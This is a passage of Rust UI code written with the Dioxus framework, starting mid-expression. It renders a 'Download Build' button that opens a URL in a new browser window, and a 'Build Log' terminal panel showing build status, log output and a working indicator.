                                        );
                                        let _ = document::eval(&format!("window.open('{}', '_blank')", url)).await;
                                    });
                                },
                                class: "w-full flex items-center justify-center gap-2 py-2 rounded text-xs font-medium bg-[var(--accent-dim)] text-[var(--accent)] border-none outline-none cursor-pointer transition-colors hover:opacity-80",
                                Download { size: 14 }
                                "Download Build"
                            }
                        }
                    }
                }
                
                // Right Column: Compiler Logs
                div {
                    class: "flex-1 flex flex-col overflow-hidden",
                    
                    div {
                        class: "flex items-center px-3 py-2 bg-[var(--surface-glass)] border-b border-[var(--border-subtle)]",
                        lucide_dioxus::FileCode { size: 12, class: "text-[var(--accent)] mr-1.5" }
                        span { class: "text-[10px] font-semibold tracking-wider text-[var(--text-secondary)] uppercase", "Build Log" }
                    }
                    
                    // Terminal buffer viewport
                    div {
                        class: "flex-1 overflow-y-auto p-3 font-mono text-xs leading-5 bg-[#0c0c0c] text-[#a8a29e]",
                        
                        // Status banner
                        div { class: "text-[var(--text-primary)] font-semibold mb-3",
                            "Status: {build_status}"
                        }
                        
                        pre { class: "m-0 font-inherit text-inherit whitespace-pre-wrap break-all text-inherit",
                            "{build_log}"
                        }
                        
                        if is_building() {
                            div { class: "flex items-center gap-1 mt-2",
                                span { class: "w-1.5 h-1.5 rounded-full bg-green-500 pulse-dot" }
                                span { class: "text-[10px] text-[var(--status-online)]", "Working..." }
                            }
                        }
                    }
                }
            }
        }
    }
}
